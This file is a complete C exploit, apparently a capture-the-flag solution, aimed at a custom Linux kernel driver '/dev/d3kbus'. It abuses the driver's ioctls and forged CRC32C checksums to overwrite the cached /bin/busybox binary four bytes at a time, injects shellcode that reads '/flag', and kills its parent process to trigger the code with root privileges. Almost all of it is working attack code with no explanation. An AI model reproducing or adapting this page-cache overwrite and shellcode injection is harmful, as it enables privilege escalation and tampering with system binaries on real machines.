#include <stdint.h>
#include <stddef.h>

#define SYS_read 0
#define SYS_write 1
#define SYS_open 2
#define SYS_close 3
#define SYS_pread64 17
#define SYS_ioctl 16
#define SYS_sendfile 40
#define SYS_getppid 110
#define SYS_kill 62
#define SYS_exit 60
#define D3KBUS_IOC_CREATE 0xc0186101UL
#define D3KBUS_IOC_SUBSCRIBE 0xc0286102UL

static inline long sc6(long n,long a,long b,long c,long d,long e,long f){
 register long r10 __asm__("r10")=d; register long r8 __asm__("r8")=e; register long r9 __asm__("r9")=f;
 long r; __asm__ volatile("syscall":"=a"(r):"a"(n),"D"(a),"S"(b),"d"(c),"r"(r10),"r"(r8),"r"(r9):"rcx","r11","memory"); return r;
}
static inline long sc3(long n,long a,long b,long c){return sc6(n,a,b,c,0,0,0);}
static inline long sc2(long n,long a,long b){return sc6(n,a,b,0,0,0,0);}
static inline long sc1(long n,long a){return sc6(n,a,0,0,0,0,0);}
static void cp(void*d,const void*s,size_t n){uint8_t*a=d;const uint8_t*b=s;while(n--)*a++=*b++;}
static void fail(void){static const char x[]="exploit failed\n";sc3(SYS_write,2,(long)x,sizeof(x)-1);sc1(SYS_exit,1);for(;;);}

struct create {uint32_t q;uint16_t max;uint16_t flags;int32_t pfd;uint32_t id;uint64_t cookie;} __attribute__((packed));
struct sub {uint64_t cookie;uint32_t flags,off,len,sv,sm;int32_t fd;uint32_t r[2];} __attribute__((packed));
struct wire {uint32_t magic;uint16_t hlen,flags;uint32_t plen,stream,tag,res;uint64_t opaque;} __attribute__((packed));
struct frame {uint32_t magic;uint16_t hlen,flags;uint32_t cid,stream;uint64_t seq,opaque;uint32_t tag,plen,off,res;} __attribute__((packed));

static uint32_t crc32c(const void *p,size_t n){const uint8_t*b=p;uint32_t c=~0U;while(n--){c^=*b++;for(int i=0;i<8;i++)c=(c>>1)^(0x82f63b78U&-(c&1));}return ~c;}
static uint32_t forge(uint8_t*p,size_t n,size_t to,uint32_t want){uint32_t ba[32]={0},co[32]={0},z=0;cp(p+to,&z,4);uint32_t base=crc32c(p,n);for(unsigned i=0;i<32;i++){uint32_t t=1U<<i;cp(p+to,&t,4);uint32_t v=crc32c(p,n)^base,m=t;for(int b=31;b>=0;b--)if(v&(1U<<b)){if(ba[b]){v^=ba[b];m^=co[b];}else{ba[b]=v;co[b]=m;break;}}}uint32_t v=want^base,a=0;for(int b=31;b>=0;b--)if(v&(1U<<b)){if(!ba[b])fail();v^=ba[b];a^=co[b];}cp(p+to,&a,4);return a;}

static void wr4(uint32_t target,uint32_t value){
 const uint32_t wl=20,so=target&~4095U,rt=target-so,wo=rt-16;
 struct create cr={.q=8,.max=2};
 struct sub su={.flags=6,.off=wo,.len=wl},du={.flags=1};
 struct wire wi={.magic=0x3361626e,.hlen=0x20,.plen=4096};
 struct frame fr={.magic=0x74747261,.hlen=0x30,.flags=3,.stream=0,.seq=1,.plen=wl,.off=wo};
 uint8_t pre[64],win[16],delivery[68];
 long ctl=sc3(SYS_open,(long)"/dev/d3kbus",0,0);if(ctl<0)fail();
 if(sc3(SYS_ioctl,ctl,D3KBUS_IOC_CREATE,(long)&cr)<0)fail();
 su.cookie=du.cookie=cr.cookie;
 if(sc3(SYS_ioctl,ctl,D3KBUS_IOC_SUBSCRIBE,(long)&su)<0)fail();
 if(sc3(SYS_ioctl,ctl,D3KBUS_IOC_SUBSCRIBE,(long)&du)<0)fail();
 long fd=sc3(SYS_open,(long)"/bin/busybox",0,0);if(fd<0)fail();
 if(sc6(SYS_pread64,fd,(long)win,16,target-16,0,0)!=16)fail();
 fr.cid=cr.id;cp(pre,&fr,48);cp(pre+48,win,16);wi.tag=forge(pre,64,32,value);
 if(sc3(SYS_write,cr.pfd,(long)&wi,32)!=32)fail();
 long off=so;if(sc6(SYS_sendfile,cr.pfd,fd,(long)&off,4096,0,0)!=4096)fail();
 if(sc3(SYS_read,su.fd,(long)delivery,68)!=68)fail();
 sc1(SYS_close,fd);sc1(SYS_close,du.fd);sc1(SYS_close,su.fd);sc1(SYS_close,cr.pfd);sc1(SYS_close,ctl);
}

void _start(void){
 static const uint8_t sh[]={0x31,0xc0,0x50,0x48,0xbb,0x2f,0x66,0x6c,0x61,0x67,0,0,0,0x53,0x48,0x89,0xe7,0x31,0xf6,0xb0,2,0x0f,5,0x89,0xc7,0x48,0x89,0xe6,0xba,0,1,0,0,0x31,0xc0,0x0f,5,0x89,0xc2,0xbf,1,0,0,0,0xb8,1,0,0,0,0x0f,5,0xeb,0xfe};
 uint8_t p[56];p[0]=0xfa;cp(p+1,sh,sizeof(sh));for(size_t i=1+sizeof(sh);i<sizeof(p);i++)p[i]=0x90;
 for(size_t i=0;i<sizeof(p);i+=4){uint32_t w;cp(&w,p+i,4);wr4(0x1ea05c+i,w);}
 static const char ok[]="patched; triggering root...\n";sc3(SYS_write,1,(long)ok,sizeof(ok)-1);
 long pp=sc1(SYS_getppid,0);sc2(SYS_kill,pp,9);sc1(SYS_exit,0);for(;;);
}
